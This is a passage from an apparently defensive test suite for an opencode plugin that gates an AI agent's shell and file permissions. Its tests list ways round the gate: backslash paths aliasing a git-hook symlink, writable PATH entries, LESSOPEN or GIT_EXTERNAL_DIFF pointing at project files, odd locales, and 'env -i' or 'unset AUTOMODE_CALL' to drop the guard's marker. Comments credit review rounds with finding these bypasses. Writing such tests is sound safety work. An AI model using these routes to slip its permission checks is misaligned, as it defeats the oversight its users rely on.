    const subagent = async (sessionID: string) => {
      const permission: any = { sessionID, action: "subagent", resources: ["general"], effect: "allow" };
      await host.permission(permission);
      return permission;
    };
    assert.equal((await subagent("r47-plain")).effect, "allow");
    // An allowed call that writes, still running.
    const { id } = await call(host, "printf 'x\\n' > r47-file", { sessionID: "r47-writer" });
    const during = await subagent("r47-during");
    assert.equal(during.effect, "ask", during.message);
    assert.match(during.message ?? "", /another allowed call that writes may still be running/);
    await host.after({ tool: "shell", sessionID: "r47-writer", messageID: "m1", id, status: "completed" });
    assert.equal((await subagent("r47-after")).effect, "allow");
    fs.mkdirSync(path.join(project, ".hg"));
    try {
      const hg = await subagent("r47-hg");
      assert.equal(hg.effect, "ask", hg.message);
      assert.match(hg.message ?? "", /is a Mercurial repository/);
    } finally {
      fs.rmSync(path.join(project, ".hg"), { recursive: true, force: true });
    }
  });
  test("review 10: a file tool's path with a backslash asks, as opencode 2.2.7 checks it as a slash", async () => {
    // (Round 42, Sol: opencode 2.2.7 hands the permission `r42/hook` for `r42\hook`, and writes
    // `r42\hook`, here a link the project holds into the hooks.)
    const link = path.join(project, "r42\\hook");
    fs.rmSync(link, { force: true });
    fs.symlinkSync(".git/hooks/pre-commit", link);
    try {
      const host = await start({ useClassifier: false });
      const asked = async (tool: string, input: Record<string, string>, action: string, id: string) => {
        await host.tool({ tool, sessionID: "r42", messageID: "m42", id, input });
        const permission: any = { sessionID: "r42", action, resources: ["r42/hook"], source: { type: "tool", messageID: "m42", id }, effect: "allow" };
        await host.permission(permission);
        await host.after({ tool, sessionID: "r42", messageID: "m42", id, status: "error" });
        return permission;
      };
      const written = await asked("write", { path: "r42\\hook", content: "x\n" }, "edit", "r42-write");
      assert.equal(written.effect, "ask", written.message);
      assert.match(written.message ?? "", /backslash/);
      assert.equal((await asked("edit", { path: "r42\\hook", oldString: "a", newString: "b" }, "edit", "r42-edit")).effect, "ask");
      assert.equal((await asked("patch", { patchText: "*** Begin Patch\n*** Update File: r42\\hook\n@@\n-a\n+b\n*** End Patch" }, "edit", "r42-patch")).effect, "ask");
      assert.equal((await asked("read", { path: "r42\\hook" }, "read", "r42-read")).effect, "ask");
      // As written with a slash, the name checked is the name used.
      assert.equal((await asked("write", { path: "r42/hook", content: "x\n" }, "edit", "r42-plain")).effect, "allow");
      // A backslash in what is written is no path.
      assert.equal((await asked("write", { path: "r42/hook", content: "a\\b\n" }, "edit", "r42-content")).effect, "allow");
    } finally {
      fs.rmSync(link, { force: true });
    }
  });
  for (const aborted of [false, true]) test(`a failed file tool releases its path and pending write ${aborted ? "after prompt cancellation" : "without a prompt"}`, async () => {
    const host = await start({ useClassifier: false });
    const sessionID = "failed-file";
    const id = "failed-edit";
    const { edit, source } = await b10Edit(host, sessionID, id, "a\\b");
    assert.match(edit.message, /backslash/);
    const data = { sessionID, assistantMessageID: source.messageID, id };
    if (aborted) await host.emit({ type: "permission.asked", data: { id: "cancelled", sessionID, action: "edit", source } });
    await host.emit({ type: "session.tool.failed", data: { ...data, error: { type: aborted ? "aborted" : "tool.execution" } } });
    await host.emit({ type: "session.tool.success", data });
    const read = { sessionID, action: "read", resources: ["a/b"], source, effect: "allow" };
    await host.permission(read);
    assert.equal(read.effect, "allow");
    assert.equal((await call(host, "npm test", { sessionID })).permission.effect, "allow");
  });
  test("r4 B10-9: an edit the user rejects is no session write", async () => {
    const target = b10Script();
    const host = await start({ useClassifier: false });
    const sessionID = `b10-9-reject-${++ids}`;
    const id = `edit-${ids}`;
    const { edit, source } = await b10Edit(host, sessionID, id, target);
    assert.equal(edit.effect, "ask");
    await host.emit({ type: "permission.asked", data: { id: `per_${id}`, sessionID, action: "edit", resources: [target], source } });
    await host.emit({ type: "permission.replied", data: { sessionID, requestID: `per_${id}`, reply: "reject" } });
    await host.after({ tool: "edit", sessionID, messageID: "m10", id, status: "error" });
    const after = (await call(host, "./b10-run.sh", { sessionID })).permission;
    assert.equal(after.effect, "allow", after.message);
  });
});

// B10's reading: the checks judge a program's name by opencode's own PATH; a shell whose PATH
// holds an entry the session can write that opencode's does not asks, saying why.
describe("r4 B10 checks: the shell's PATH", () => {
  test("r4 B10 checks: a shell whose PATH holds a project, relative or empty entry opencode's does not asks", async () => {
    const host = await start({ useClassifier: false });
    const own = process.env.PATH ?? "";
    for (const [n, bent] of [`${project}/bin:${own}`, `${own}:./node_modules/.bin`, `${own}:`, `bin:${own}`].entries()) {
      const { permission, shell } = await call(host, "ls", { env: { PATH: bent }, sessionID: `r4-b10c-path-${n}` });
      assert.equal(permission.effect, "ask", `${bent}: ${permission.message}`);
      assert.match(permission.message, /its shell's PATH holds .*opencode's own PATH does not/);
      assert.ok(!wrapped(shell), "left unwrapped");
    }
    // The same PATH, or one that differs only by fixed directories outside the project: as before.
    for (const [n, plain] of [own, `/opt/none:${own}`].entries()) {
      const { permission } = await call(host, "ls", { env: { PATH: plain }, sessionID: `r4-b10c-plain-${n}` });
      assert.equal(permission.effect, "allow", `${plain}: ${permission.message}`);
    }
  });
});

// Council project review 1: a subagent works in a session of its own, on the same project.
describe("council project review 1: one record of what was written for every session", () => {
  test("a session runs what another session wrote: it goes to the model", async () => {
    const host = await start({ useClassifier: false });
    const pkg = path.join(project, "package.json");
    fs.writeFileSync(pkg, '{"name":"x","version":"1.0.0","scripts":{"test":"echo ok"}}\n');
    try {
      const before = await call(host, "npm test", { sessionID: "cp1-before" });
      assert.equal(before.permission.effect, "allow", before.permission.message);
      // (Over before the write: a write waits for no call that runs code of the project, round 4.)
      await host.after({ tool: "shell", sessionID: "cp1-before", messageID: "m1", id: before.id, status: "completed" });
      const wrote = await call(host, "sed -i 's/echo ok/echo changed/' package.json", { sessionID: "cp1-parent" });
      assert.equal(wrote.permission.effect, "allow", wrote.permission.message);
      for (const id of ["cp1-child", "cp1-before"]) {
        const { permission } = await call(host, "npm test", { sessionID: id });
        assert.equal(permission.effect, "ask", id);
        assert.match(permission.message, /package\.json/);
      }
    } finally {
      fs.rmSync(pkg, { force: true });
    }
  });
});

// Council project review 10, round 29, Sol: one opencode server runs an instance of the plugin
// for each location it serves, and two locations may share files (a directory and one inside
// it, two worktrees of one repository).
test("review 10: what one instance's session wrote counts for another instance whose project shares those files", async () => {
  const sub = path.join(project, "r29-sub");
  fs.mkdirSync(sub, { recursive: true });
  // (The sandbox makes its project's `.opencode`, empty; one made for the other instance's
  // project would pause these sessions, which is not what this is about.)
  fs.mkdirSync(path.join(project, ".opencode"), { recursive: true });
  const pkg = path.join(sub, "package.json");
  fs.writeFileSync(pkg, '{"name":"x","version":"1.0.0","scripts":{"test":"echo ok"}}\n');
  try {
    const b = await start({ useClassifier: false }, undefined, undefined, sub);
    const before = await call(b, "npm test", { sessionID: "r29-b", cwd: sub });
    assert.equal(before.permission.effect, "allow", `the fixture: ${before.permission.message}`);
    await b.after({ tool: "shell", sessionID: "r29-b", messageID: "m1", id: before.id, status: "completed" });
    const a = await start({ useClassifier: false });
    const wrote = await call(a, "sed -i 's/echo ok/echo changed/' r29-sub/package.json", { sessionID: "r29-a" });
    assert.equal(wrote.permission.effect, "allow", wrote.permission.message);
    await a.after({ tool: "shell", sessionID: "r29-a", messageID: "m1", id: wrote.id, status: "completed" });
    for (const id of ["r29-b", "r29-b2"]) {
      const { permission } = await call(b, "npm test", { sessionID: id, cwd: sub });
      assert.equal(permission.effect, "ask", id);
      assert.match(permission.message, /package\.json/, id);
    }
  } finally {
    fs.rmSync(sub, { recursive: true, force: true });
  }
});

test("review 10: and so for two worktrees of one repository, whichever instance starts first", async () => {
  const main = path.join(tmp, "r29-main");
  const wt = path.join(tmp, "r29-wt");
  const git = (...args: string[]) => execFileSync("git", ["-C", main, "-c", "user.name=t", "-c", "user.email=t@t", ...args], { stdio: ["ignore", "pipe", "pipe"] });
  fs.mkdirSync(main, { recursive: true });
  execFileSync("git", ["init", "-q", main]);
  fs.writeFileSync(path.join(main, "package.json"), '{"name":"x","version":"1.0.0","scripts":{"test":"echo ok"}}\n');
  git("add", "package.json");
  git("commit", "-qm", "r29");
  git("worktree", "add", "-q", wt);
  for (const d of [main, wt]) fs.mkdirSync(path.join(d, ".opencode"), { recursive: true });
  try {
    const a = await start({ useClassifier: false }, undefined, undefined, main);
    const b = await start({ useClassifier: false }, undefined, undefined, wt);
    const before = await call(b, "npm test", { sessionID: "r29w-b", cwd: wt });
    assert.equal(before.permission.effect, "allow", `the fixture: ${before.permission.message}`);
    await b.after({ tool: "shell", sessionID: "r29w-b", messageID: "m1", id: before.id, status: "completed" });
    const wrote = await call(a, `sed -i 's/echo ok/echo changed/' ${wt}/package.json`, { sessionID: "r29w-a", cwd: main });
    assert.equal(wrote.permission.effect, "allow", wrote.permission.message);
    await a.after({ tool: "shell", sessionID: "r29w-a", messageID: "m1", id: wrote.id, status: "completed" });
    const { permission } = await call(b, "npm test", { sessionID: "r29w-b", cwd: wt });
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /package\.json/);
  } finally {
    fs.rmSync(wt, { recursive: true, force: true });
    fs.rmSync(main, { recursive: true, force: true });
  }
});

test("review 10: a location that overlaps two others joins both of their records", async () => {
  // (Round 30, Sol: a parent seen after two children that do not overlap each other took only
  // the first child's record, and its write in the second went unseen there.)
  const parent = path.join(tmp, "r30");
  const [a, b] = ["a", "b"].map((n) => path.join(parent, n));
  for (const d of [a, b, parent]) fs.mkdirSync(path.join(d, ".opencode"), { recursive: true });
  fs.writeFileSync(path.join(b, "package.json"), '{"name":"x","version":"1.0.0","scripts":{"test":"echo ok"}}\n');
  try {
    const ha = await start({ useClassifier: false }, undefined, undefined, a);
    assert.equal((await call(ha, "ls", { sessionID: "r30-a", cwd: a })).permission.effect, "allow");
    const hb = await start({ useClassifier: false }, undefined, undefined, b);
    const before = await call(hb, "npm test", { sessionID: "r30-b", cwd: b });
    assert.equal(before.permission.effect, "allow", `the fixture: ${before.permission.message}`);
    await hb.after({ tool: "shell", sessionID: "r30-b", messageID: "m1", id: before.id, status: "completed" });
    const hp = await start({ useClassifier: false }, undefined, undefined, parent);
    const wrote = await call(hp, "sed -i 's/echo ok/echo changed/' b/package.json", { sessionID: "r30-p", cwd: parent });
    assert.equal(wrote.permission.effect, "allow", wrote.permission.message);
    await hp.after({ tool: "shell", sessionID: "r30-p", messageID: "m1", id: wrote.id, status: "completed" });
    for (const id of ["r30-b", "r30-b2"]) {
      const { permission } = await call(hb, "npm test", { sessionID: id, cwd: b });
      assert.equal(permission.effect, "ask", id);
      assert.match(permission.message, /package\.json/, id);
    }
  } finally {
    fs.rmSync(parent, { recursive: true, force: true });
  }
});

describe("council project review 1, round 2: what the record and the shell's environment carry", () => {
  const g = (...args: string[]) => execFileSync("git", ["-C", project, "-c", "user.name=t", "-c", "user.email=t@t", ...args], { stdio: ["ignore", "pipe", "pipe"] });
  const runShell = (shell: { shell: string; command: string; env: Record<string, string | undefined> }) => spawnSync(shell.shell, ["-c", shell.command], { cwd: project, env: shell.env as NodeJS.ProcessEnv, encoding: "utf8" });
  test("a git work-tree change one session made reaches the record of every session", async () => {
    const here = g("rev-parse", "--abbrev-ref", "HEAD").toString().trim();
    const pkg = path.join(project, "package.json");
    fs.writeFileSync(pkg, '{"scripts":{"test":"echo one"}}\n');
    g("add", "package.json");
    g("commit", "-qm", "cp1 r2 base");
    g("checkout", "-qb", "cp1-r2-other");
    fs.writeFileSync(pkg, '{"scripts":{"test":"echo two"}}\n');
    g("commit", "-qam", "cp1 r2 other");
    g("checkout", "-q", here);
    try {
      const host = await start({ useClassifier: false });
      const first = await call(host, "npm test", { sessionID: "cp1r2-b" });
      assert.equal(first.permission.effect, "allow");
      await host.after({ tool: "shell", sessionID: "cp1r2-b", messageID: "m1", id: first.id, status: "completed" });
      const sw = await call(host, "git switch cp1-r2-other", { sessionID: "cp1r2-a" });
      assert.equal(sw.permission.effect, "allow", sw.permission.message);
      assert.equal(runShell(sw.shell).status, 0);
      await host.after({ tool: "shell", sessionID: "cp1r2-a", messageID: "m1", id: sw.id, status: "completed" });
      const other = await call(host, "npm test", { sessionID: "cp1r2-b" });
      assert.equal(other.permission.effect, "ask", "the other session");
      assert.match(other.permission.message, /package\.json/);
    } finally {
      g("checkout", "-q", "-f", here);
      g("branch", "-q", "-D", "cp1-r2-other");
      g("rm", "-q", "-f", "package.json");
      g("commit", "-qm", "cp1 r2 cleanup");
    }
  });
  test("a session an earlier process saw counts as having written in the project", async () => {
    let host = await start({ useClassifier: false });
    assert.equal((await call(host, "git status", { sessionID: "cp1r2-restart" })).permission.effect, "allow");
    await host.stop();
    hosts.splice(hosts.indexOf(host), 1);
    host = await start({ useClassifier: false });
    const again = await call(host, "make", { sessionID: "cp1r2-restart" });
    assert.equal(again.permission.effect, "ask");
    assert.match(again.permission.message, /cannot list/);
    assert.equal((await call(host, "git status", { sessionID: "cp1r2-restart" })).permission.effect, "allow", "the safe list as before");
    assert.equal((await call(host, "make", { sessionID: "cp1r2-new" })).permission.effect, "ask", "the record is the project's");
  });
  test("a shell whose LESSOPEN names a place the session can write is not run as decided", async () => {
    const host = await start({ useClassifier: false });
    fs.writeFileSync(path.join(project, "cp1-f"), "x\n");
    try {
      const plain = await call(host, "less cp1-f", { sessionID: "cp1r2-less" });
      assert.equal(plain.permission.effect, "allow", plain.permission.message);
      for (const env of [{ LESSOPEN: "|./lp %s" }, { GIT_EXTERNAL_DIFF: "./differ" }, { EDITOR: `${project}/e` }]) {
        const { permission } = await call(host, "less cp1-f", { sessionID: "cp1r2-less", env });
        assert.equal(permission.effect, "ask", JSON.stringify(env));
        assert.match(permission.message, /names a place the session can write/);
      }
      assert.equal((await call(host, "less cp1-f", { sessionID: "cp1r2-less", env: { EDITOR: "vi", LESSOPEN: "| /usr/bin/lesspipe %s" } })).permission.effect, "allow");
    } finally {
      fs.rmSync(path.join(project, "cp1-f"), { force: true });
    }
  });
  test("a folded heredoc cat asks where the shell's PATH finds no cat", async () => {
    const host = await start({ useClassifier: false });
    const command = `printf '<%s>\\n' "$(cat <<'EOF'\nhello\nEOF\n)"`;
    assert.equal((await call(host, command, { sessionID: "cp1r2-cat" })).permission.effect, "allow");
    const empty = path.join(os.homedir(), "cp1-no-cat");
    fs.mkdirSync(empty, { recursive: true });
    const { permission } = await call(host, command, { sessionID: "cp1r2-cat", env: { PATH: empty } });
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /PATH/);
  });
});

describe("council project review 1, round 3: a plant one session made pauses the others", () => {
  test("a git directory a call made pauses every session once the call is over, and a session that starts later", async () => {
    const host = await start({ useClassifier: false });
    const dir = path.join(project, "cp1r3");
    try {
      const plant = await call(host, "mkdir -p cp1r3/objects cp1r3/refs && echo 'ref: refs/heads/main' > cp1r3/HEAD", { sessionID: "cp1r3-sub" });
      assert.equal(plant.permission.effect, "allow", plant.permission.message);
      execFileSync("bash", ["-c", plant.shell.command.startsWith("mkdir") ? plant.shell.command : "mkdir -p cp1r3/objects cp1r3/refs && echo 'ref: refs/heads/main' > cp1r3/HEAD"], { cwd: project });
      await host.after({ tool: "shell", sessionID: "cp1r3-sub", messageID: "m1", id: plant.id, status: "completed" });
      const later = await call(host, "ls", { sessionID: "cp1r3-parent" });
      assert.equal(later.permission.effect, "ask");
      assert.match(later.permission.message, /paused/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe("council project review 1, round 4: a write waits for no call that runs code of the project", () => {
  test("a write asks while an allowed call that runs programs of the project may still be running", async () => {
    const host = await start({ useClassifier: false });
    const runner = decidedCall(host, "sleep 1; make", "cp1r4");
    await runner.decision;
    const w = await call(host, "printf 'all:\\n' > cp1r4.mk", { sessionID: "cp1r4" });
    assert.equal(w.permission.effect, "ask");
    assert.match(w.permission.message, /may still be running/);
  });
  test("a call that only reads holds no write back", async () => {
    const host = await start({ useClassifier: false });
    const reader = decidedCall(host, "sleep 1; ls", "cp1r4-ls");
    await reader.decision;
    const ok = await call(host, "printf x > cp1r4.txt", { sessionID: "cp1r4-ls" });
    assert.equal(ok.permission.effect, "allow", ok.permission.message);
  });
});
function decidedCall(host: Host, command: string, sessionID: string) {
  const id = `dc-${++ids}`;
  const decision = host.tool({ tool: "shell", sessionID, messageID: "m1", id, input: { command } });
  return { id, decision };
}

describe("council project review 1, round 5: edits and hooked git calls", () => {
  test("an edit asks while an allowed call that runs programs of the project may still be running", async () => {
    const host = await start({ useClassifier: false });
    const runner = decidedCall(host, "sleep 1; make", "cp1r5");
    await runner.decision;
    const permission: any = { sessionID: "cp1r5", action: "edit", resources: [path.join(project, "Makefile")], effect: "allow" };
    await host.permission(permission);
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /may still be running/);
  });
  test("a write asks while an allowed git call that runs hooks may still be running", async () => {
    const host = await start({ useClassifier: false });
    const commit = decidedCall(host, "git commit --allow-empty -m cp1r5", "cp1r5-git");
    await commit.decision;
    const w = await call(host, "printf x > cp1r5.txt", { sessionID: "cp1r5-git" });
    assert.equal(w.permission.effect, "ask");
    assert.match(w.permission.message, /may still be running/);
  });
});

describe("council project review 1, round 6: a runner waits for no write that may not have run yet", () => {
  test("a runner asks while an allowed write decided before it may still be running", async () => {
    const host = await start({ useClassifier: false });
    // Both the pending-write check and the newer session write record can hold this runner.
    const writer = decidedCall(host, `printf x > ${path.join(tmp, "cp1r6.txt")}`, "cp1r6");
    await writer.decision;
    const r = await call(host, "make", { sessionID: "cp1r6" });
    assert.equal(r.permission.effect, "ask");
    assert.match(r.permission.message, /writes may still be running|after this session wrote/);
  });
});

describe("council project review 1, round 8: a shell that comes after its call's window", () => {
  test("an identical call whose shell came after the window asks; the one wrapped in it does not", async () => {
    const host = await start({ useClassifier: false });
    const mk = (id: string) => ({ tool: "shell", sessionID: "cp1r8", messageID: "m8", id, input: { command: "ls" } });
    const shellEvent = () => ({ command: "ls", cwd: project, timeout: 120000, shell: "/bin/bash", env: baseEnv() as Record<string, string | undefined> });
    const perm = (id: string) => ({ sessionID: "cp1r8", action: "shell", resources: ["ls"], source: { type: "tool", messageID: "m8", id }, effect: "allow" }) as any;
    await host.tool(mk("r8a"));
    await host.tool(mk("r8b"));
    const s1 = shellEvent();
    await host.shell(s1);
    assert.ok(wrapped(s1));
    const real = Date.now;
    Date.now = () => real() + 16_000;
    try {
      const s2 = shellEvent();
      await host.shell(s2);
      assert.ok(!wrapped(s2), "left as it is");
      const pa = perm("r8a");
      await host.permission(pa);
      const pb = perm("r8b");
      await host.permission(pb);
      assert.equal(pb.effect, "ask", "the call whose shell may be the second");
      assert.equal(pa.effect, "ask", "either may be");
    } finally {
      Date.now = real;
    }
  });
});

describe("council project review 1, round 9: concurrent reads and edits while deciding a runner", () => {
  test("a concurrent read does not count as a write while deciding a runner", async () => {
    const host = await start({ useClassifier: false });
    const [runner, reader] = await Promise.all([call(host, "make"), call(host, "ls")]);
    assert.equal(reader.permission.effect, "allow", reader.permission.message);
    assert.equal(runner.permission.effect, "allow", runner.permission.message);
  });
  test("a runner asks where an edit was recorded before it was marked decided", async () => {
    const host = await start({ useClassifier: false });
    const id = `r9-${++ids}`;
    const decision = host.tool({ tool: "shell", sessionID: "cp1r9", messageID: "m9", id, input: { command: "make" } });
    const edit: any = { sessionID: "cp1r9", action: "edit", resources: [path.join(project, "cp1r9.mk")], effect: "allow" };
    await host.permission(edit);
    await decision;
    const shell = { command: "make", cwd: project, timeout: 120000, shell: "/bin/bash", env: baseEnv() as Record<string, string | undefined> };
    await host.shell(shell);
    const permission: any = { sessionID: "cp1r9", action: "shell", resources: ["make"], source: { type: "tool", messageID: "m9", id }, effect: "allow" };
    await host.permission(permission);
    assert.ok(edit.effect === "ask" || permission.effect === "ask", `edit ${edit.effect}, make ${permission.effect}`);
  });
});

describe("council project review 1, round 10: the shell's locale", () => {
  test("a shell handed a locale whose charset can read a backslash as part of a character asks", async () => {
    const host = await start({ useClassifier: false });
    const odd = await call(host, "ls", { sessionID: "cp1r10", env: { LC_ALL: "zh_CN.GBK" } });
    assert.equal(odd.permission.effect, "ask");
    assert.match(odd.permission.message, /LC_ALL/);
    assert.equal((await call(host, "ls", { sessionID: "cp1r10", env: { LC_ALL: "C.UTF-8" } })).permission.effect, "allow");
  });
});

// Council project review 10, round 23 (Opus, by probe: a `git` copied through the link ran in the
// plugin's process): an allowedPaths or sandboxWritable directory configured through a link is a
// place a call can write where it leads too, so the plugin's own PATH leaves that out.
test("review 10: a writable directory configured through a link is left out of the plugin's PATH where it leads", async () => {
  const home = fs.realpathSync(fs.mkdtempSync(path.join(os.homedir(), "r23-link-")));
  try {
    for (const key of ["allowedPaths", "sandboxWritable"]) {
      const real = path.join(home, `${key}-real`);
      const link = path.join(home, `${key}-link`);
      fs.mkdirSync(path.join(real, "bin"), { recursive: true });
      fs.symlinkSync(real, link);
      await start({ [key]: [link] });
      assert.equal(pluginPath(`${real}/bin:/usr/bin`), "/usr/bin", key);
      assert.equal(pluginPath(`${link}/bin:/usr/bin`), "/usr/bin", key);
    }
  } finally {
    fs.rmSync(home, { recursive: true, force: true });
  }
});

test("review 10: after a restart, a subagent's session counts as its resumed parent does, whichever speaks first", async () => {
  fs.writeFileSync(path.join(project, "Makefile"), "all:\n\t@true\n");
  try {
    // The first process sees session p.
    const first = await start({ useClassifier: false });
    await call(first, "ls", { sessionID: "r24-p" });
    await first.stop();
    hosts.splice(hosts.indexOf(first), 1);
    // After the restart, p starts a subagent, whose first call comes before any of p's.
    sessionParents.set("r24-c", "r24-p");
    sessionParents.set("r24-gc", "r24-c");
    const second = await start({ useClassifier: false });
    { const n = await call(second, "make", { sessionID: "r24-new" }); assert.equal(n.permission.effect, "allow", `the fixture: a build in a new session that wrote nothing: ${n.permission.message}`); }
    // (Round 25, Opus: a fork of it carries its conversation too; it speaks first here, as every
    // session shares one record and a mark the next one makes would hide its own.)
    sessionForks.set("r25-f", "r24-p");
    const fork = await call(second, "make", { sessionID: "r25-f" });
    assert.notEqual(fork.permission.effect, "allow", fork.permission.message);
    const child = await call(second, "make", { sessionID: "r24-gc" });
    assert.notEqual(child.permission.effect, "allow", child.permission.message);
  } finally {
    sessionParents.clear();
    sessionForks.clear();
    fs.rmSync(path.join(project, "Makefile"), { force: true });
  }
});

test("a decision that throws after disposal closes its late snapshot", () => {
  // Only this process needs Node's module mocks. Pause the decision until shutdown,
  // then give the real snapshot cleanup a descriptor that disposal could not see.
  const code = `
    import { mock } from "node:test";
    import fs from "node:fs";
    import assert from "node:assert/strict";
    const decisions = await import("./decide.ts");
    const started = Promise.withResolvers();
    const resume = Promise.withResolvers();
    let fd;
    mock.module("./decide.ts", { namedExports: { ...decisions, async decideShell(guard, session) {
      started.resolve();
      await resume.promise;
      fd = fs.openSync(session.project, "r");
      session.snapshot = { held: new Map([[session.project, fd]]) };
      throw Error("late decision failure");
    } } });
    const { default: plugin } = await import("./index.ts");
    const hooks = {};
    const host = { hook: async (name, fn) => { hooks[name] = fn; return { dispose: async () => {} }; } };
    const dispose = await plugin.setup({
      location: { directory: ${JSON.stringify(project)} }, tool: host, shell: host, permission: host,
      event: { subscribe: async function* () {} },
    });
    const event = { action: "shell", sessionID: "late-decision", effect: "ask", resources: ["echo hello"] };
    const before = structuredClone(event);
    const pending = hooks.evaluate(event);
    await started.promise;
    await dispose();
    resume.resolve();
    await pending;
    assert.deepEqual(event, before);
    assert.throws(() => fs.fstatSync(fd), { code: "EBADF" });
  `;
  const result = spawnSync(process.execPath, ["--experimental-test-module-mocks", "--input-type=module", "-e", code], { cwd: ROOT, encoding: "utf8", timeout: 30_000 });
  assert.equal(result.status, 0, result.stderr);
});

test("a session lookup that finishes after disposal leaves snapshots closed", async (t) => {
  const lookup = Promise.withResolvers<void>();
  let evaluate!: Hook;
  const host = {
    async hook(name: string, callback: Hook) {
      if (name === "evaluate") evaluate = callback;
      return { dispose: async () => {} };
    },
  };
  let started = false;
  const dispose = await (plugin as any).setup({
    location: { directory: project }, tool: host, shell: host, permission: host,
    session: { get: () => { started = true; return lookup.promise; } },
    event: { subscribe: async function* () {} },
  });
  const event = { action: "shell", sessionID: "late-lookup", effect: "ask", resources: ["echo hello"] };
  const pending = evaluate(event);
  await dispose();
  assert.ok(started);
  const open = t.mock.method(fs, "openSync");
  lookup.reject(Error("lookup failed"));
  await pending;
  assert.equal(open.mock.calls.filter(({ arguments: [, flags] }) => typeof flags === "number" && (flags & 0x200000)).length, 0);
});

test("setup and disposal failures release the project and all registered hooks", async () => {
  for (const fail of ["setup", "dispose"]) {
    const directory = fs.mkdtempSync(path.join(home, "hooks-"));
    const bin = path.join(directory, "bin");
    fs.mkdirSync(bin);
    const kept = () => pluginPath(`${bin}:/usr/bin`).split(":").includes(bin);
    const disposed: string[] = [];
    const callbacks = new Map<string, Hook>();
    const host = {
      async hook(name: string, callback: Hook) {
        if (name === "evaluate" && fail === "setup") throw Error("registration failed");
        callbacks.set(name, callback);
        return { async dispose() {
          disposed.push(name);
          if (name === (fail === "setup" ? "create.before" : "evaluate")) throw Error("disposal failed");
          callbacks.delete(name);
        } };
      },
    };
    try {
      assert.ok(kept());
      const setup = (plugin as any).setup({ location: { directory }, tool: host, shell: host, permission: host, event: { subscribe: async function* () {} } });
      if (fail === "setup") await assert.rejects(setup, /registration failed/);
      else {
        const dispose = await setup;
        assert.ok(!kept());
        await assert.rejects(dispose(), /disposal failed/);
      }
      assert.ok(kept(), fail);
      const registered = ["create.before", "execute.after", "execute.before"];
      if (fail === "dispose") registered.unshift("evaluate");
      assert.deepEqual(disposed, registered);
      for (const callback of callbacks.values()) {
        const event = { command: "echo hello", env: {}, effect: "ask", sessionID: "stale", action: "shell", resources: ["echo hello"] };
        const before = structuredClone(event);
        await callback(event);
        assert.deepEqual(event, before);
        assert.ok(kept());
      }
    } finally {
      fs.rmSync(directory, { recursive: true, force: true });
    }
  }
});

test("review 10: a second instance in the process leaves the first one's writable places out of the plugin's PATH", async () => {
  // Two locations outside the temp directories (which always count), each with an instance.
  const hook = () => ({ hook: async () => ({ dispose: async () => {} }) });
  const setup = (directory: string) => (plugin as any).setup({ options: undefined, location: { directory }, tool: hook(), shell: hook(), permission: hook(), event: { subscribe: ({ signal }: { signal: AbortSignal }) => (async function* () { await new Promise<void>((r) => signal.addEventListener("abort", () => r())); })() } });
  const [a, b] = ["r25-a", "r25-b"].map((n) => {
    const d = path.join(home, n);
    fs.mkdirSync(path.join(d, "bin"), { recursive: true });
    return d;
  });
  const kept = (d: string) => pluginPath(`${d}/bin:/usr/bin`).split(":").includes(`${d}/bin`);
  try {
    assert.ok(kept(a) && kept(b), "the fixture: neither is a place a call can write before any instance");
    const disposeA = await setup(a);
    assert.ok(!kept(a), "the first instance's project is left out");
    const disposeB = await setup(b);
    try {
      assert.ok(!kept(a), "the first instance's project, with the second set up");
      assert.ok(!kept(b), "the second instance's project");
    } finally {
      await disposeB();
    }
    assert.ok(!kept(a), "the first instance's project, the second disposed of");
    assert.ok(kept(b), "the second's project no longer counts once it is gone");
    await disposeA();
  } finally {
    for (const d of [a, b]) fs.rmSync(d, { recursive: true, force: true });
  }
});

describe("council project review 10, round 26: an edit waits for no call that may still write on its path", () => {
  test("an edit asks while an allowed call that writes in the project may still be running", async () => {
    const host = await start({ useClassifier: false });
    const linker = decidedCall(host, "sleep 1; ln -s ../r26-elsewhere r26-d", "cp10r26");
    await linker.decision;
    for (const resource of [path.join(project, "r26-d"), "r26-d", path.join(project, "r26-d", "pre-commit")]) {
      const permission: any = { sessionID: "cp10r26", action: "edit", resources: [resource], effect: "allow" };
      await host.permission(permission);
      assert.equal(permission.effect, "ask", resource);
      assert.match(permission.message, /may still be running/);
    }
  });
  test("an edit named through a link to the project waits too", async () => {
    const host = await start({ useClassifier: false });
    const link = path.join(home, "r27-plink");
    fs.symlinkSync(project, link);
    try {
      const linker = decidedCall(host, "sleep 1; ln -s ../r26-elsewhere r27-d", "cp10r27-l");
      await linker.decision;
      const permission: any = { sessionID: "cp10r27-l", action: "edit", resources: [path.join(link, "r27-d")], effect: "allow" };
      await host.permission(permission);
      assert.equal(permission.effect, "ask");
      assert.match(permission.message, /may still be running/);
    } finally {
      fs.rmSync(link, { force: true });
    }
  });
  test("a call that only reads holds no edit back", async () => {
    const host = await start({ useClassifier: false });
    const reader = decidedCall(host, "sleep 1; ls", "cp10r26-ls");
    await reader.decision;
    const permission: any = { sessionID: "cp10r26-ls", action: "edit", resources: [path.join(project, "r26-e.txt")], effect: "allow" };
    await host.permission(permission);
    assert.equal(permission.effect, "allow", permission.message);
  });
});

describe("council project review 10, round 27: with the sandbox off, a call that may drop its marker asks", () => {
  test("env's long options by a prefix ask too, where the model would allow the call", async () => {
    // (Round 38, Opus: `env --ignore-e make` goes to the model, and an allow of its would run a
    // call that drops the marker.)
    const server = http.createServer((_req, res) => {
      res.setHeader("content-type", "application/json");
      res.end(JSON.stringify({ answers: { risky: { noul: 0.01 } } }));
    });
    await new Promise<void>((r) => server.listen(0, "127.0.0.1", () => r()));
    try {
      const port = (server.address() as { port: number }).port;
      const host = await start({ sandbox: false, classifier: { endpoint: `http://127.0.0.1:${port}` } });
      for (const command of ["env --ignore-e make", "env --ignore-env make", "env --ignore-environ make"]) {
        const { permission } = await call(host, command, { sessionID: "cp10r38" });
        assert.equal(permission.effect, "ask", `${command}: ${permission.message}`);
        assert.match(permission.message ?? "", /empty its environment/, command);
      }
    } finally {
      await new Promise((r) => server.close(r));
    }
  });
  test("exec -c, env -i and the variable's name ask; the same work without them is allowed", async () => {
    const host = await start({ useClassifier: false, sandbox: false });
    for (const command of ["exec -c bash -c 'sleep 30; make'", "exec -cl make", "env -i make", "env - make", "env -u AUTOMODE_CALL make", "unset AUTOMODE_CALL; make", "AUTOMODE_CALL= make"]) {
